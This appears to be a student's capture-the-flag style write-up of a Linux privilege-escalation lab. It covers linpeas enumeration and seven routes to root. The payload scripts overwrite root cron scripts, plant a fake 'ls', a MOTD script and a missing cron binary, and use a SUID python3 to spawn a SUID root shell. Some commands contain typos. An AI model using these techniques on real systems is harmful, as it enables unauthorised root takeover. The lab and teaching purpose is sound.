# Enumeration

Manual enumeration before any exploitations. 

## Linpeas


`wget -q -O /tmp/linpeas.sh https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh && bash /tmp/linpeas.sh`

This is to download the linpeas.sh files

<img width="1266" height="704" alt="image" src="https://github.com/user-attachments/assets/7164bf63-1f0f-4988-b3e6-d132bb3542ba" />




**Commands ran**

To check user

`id; sudo -l`

SUID binaries

`find / -perm -4000 -type f 2>/dev/null`

Cron jobs

`ls -la /etc/cron.d/`

# World-writable directories

`find /opt /usr/local /etc -writable -type d 2>/dev/null`

# Check lab-specific paths
```
ls -la /opt/lab/bin/
cat /etc/profile.d/lab-path.sh
ls -ld /etc/update-motd.d/
```


<img width="889" height="320" alt="image" src="https://github.com/user-attachments/assets/901404d7-184e-4d11-a137-5f342f516502" />

# V1 = Writable Cron Script (backup.sh)

Vulnerability: World-Writable script executed by root cron

## Steps

1. Overwrite `backup.sh` with a payload that copies `/bin/bash` and sets the SUID bit:

```
cat > /opt/lab/bin/backup.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
```

2. Wait for the cron to fire, then verify with this: 


` ls `la /tmp/rootshell`

Spawn the root shell and then continue to spawn the root shell:

`/tmp/rootshell -p`
`id`

<img width="811" height="94" alt="image" src="https://github.com/user-attachments/assets/842d1903-c0d5-43a9-83e7-d583e28c100c" />

# V2 Sudo Wildcard

## Vulnerability

Sudo rule allows arbitrary command execution via `find -exec`

Steps

List the tools directory to find a valid path

`ls /opt/lab/tools/`

Use `find -exec` tp spawn the root shell


Keep checking every minute with `ls -la /tmp/rootshell` to check the timestamp to run


<img width="596" height="88" alt="image" src="https://github.com/user-attachments/assets/8a7766a3-f872-437a-9852-a2882f0598bf" />

 Run `/tmp/rootshell -p` to enter, along with `id` for verification also with `cat /opt/lab/scripts/rotate.sh` to verify the file

<img width="806" height="80" alt="image" src="https://github.com/user-attachments/assets/6d998514-512c-4eba-9772-4bf6bda1581a" />


<img width="919" height="143" alt="image" src="https://github.com/user-attachments/assets/561cbc35-5d33-47db-953c-a074b9791d23" />


# V3 #Writeable Cron Script (rotate.sh)


Vulnerability: World writable script executed by root cron

Overwrite `rotate.shj` with a payload that creates a SUID bash shell

```
cat > /opt/lab/scripts/rotate.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
```

Wait 5 minutes for cron to fire and check the timestamp

`ls -la /tmp/rootshell`

Once the timestamp updates, open the root shell:

`tmp/rootshell -p
id
`

<img width="919" height="143" alt="image" src="https://github.com/user-attachments/assets/c5ec3e5e-6a0c-4c39-ab22-c51b0918a36d" />








# V4 Missing Cron Binary (agent)

Vulnerability: Cron references a binary that doesn't exist in a writeable directory.


Steps

Create a missing binary with the payload:

```
cat > /opt/lab/bin/agent <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
chmod +x /opt/lab/bin/agent
```

Verify the script

`cat /opt/lab/bin/agent`

<img width="549" height="75" alt="image" src="https://github.com/user-attachments/assets/430fab13-c1e0-4744-ac2f-f79bc8e5da05" />

Wait for cron to fire, and confirm it with the timestamp

<img width="670" height="66" alt="image" src="https://github.com/user-attachments/assets/cbae341b-daf5-4d43-a7f5-fbfd1070306c" />


Confirm with `/tmp/rootshell -p` and then `id` for confirmation within the shell if the account has root permissions, which will show as:

`euid=0(root)`

<img width="703" height="85" alt="image" src="https://github.com/user-attachments/assets/00b6abc7-e9c2-4008-a4d6-58ae0455579d" />


# V5 - PATH Hijack

Vulnerability: Writable directory pretended to root's PATH at login 

Steps

## Plant a fake 'ls' that runs the payload before passing through

```
cat > /opt/lab/bin/ls <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
exec /usr/bin/ls "$@"
EOF
chmod +x /opt/lab/bin/ls
```

It is triggered by opening a new SSH login session. SSH on a new terminal again to trigger it

The login shell sources profile.d, sees the fake ls first. On this terminal, run `ls -la /tmp/rootshell`

<img width="730" height="121" alt="image" src="https://github.com/user-attachments/assets/cb4100a7-7c9d-4f9a-b0a2-d3c3bca4d3ec" />

While it says permission denied, it tried to run but /tmp/rootshell already exists and is owned by root, so it can't be overwritten. The timestamp updated, which is proof the payload ran.

Run `/tmp/rootshell` along with `id` for confirmation

<img width="685" height="146" alt="image" src="https://github.com/user-attachments/assets/26678c23-c541-4017-9bad-d3640e3b54fd" />



# V6 Writable MOTD Directory

Vulnerability: MOTD Directory writable by  unprivileged users

Plant a script n the MOTD directory

```
cat > /etc/update-motd.d/99-lab-pwn <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
chmod +x /etc/update-motd.d/99-lab-pwn
```

Open a new SSH session to trigger MOTD scripts

<img width="730" height="82" alt="image" src="https://github.com/user-attachments/assets/4873ab4b-09cf-4436-981a-996bd196df19" />


V7 - SUID Binary (python3)

Vulnerability: Custom python 3 binary with SUID bit set

This one is simple and a one liner

```
/opt/lab/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
id
```

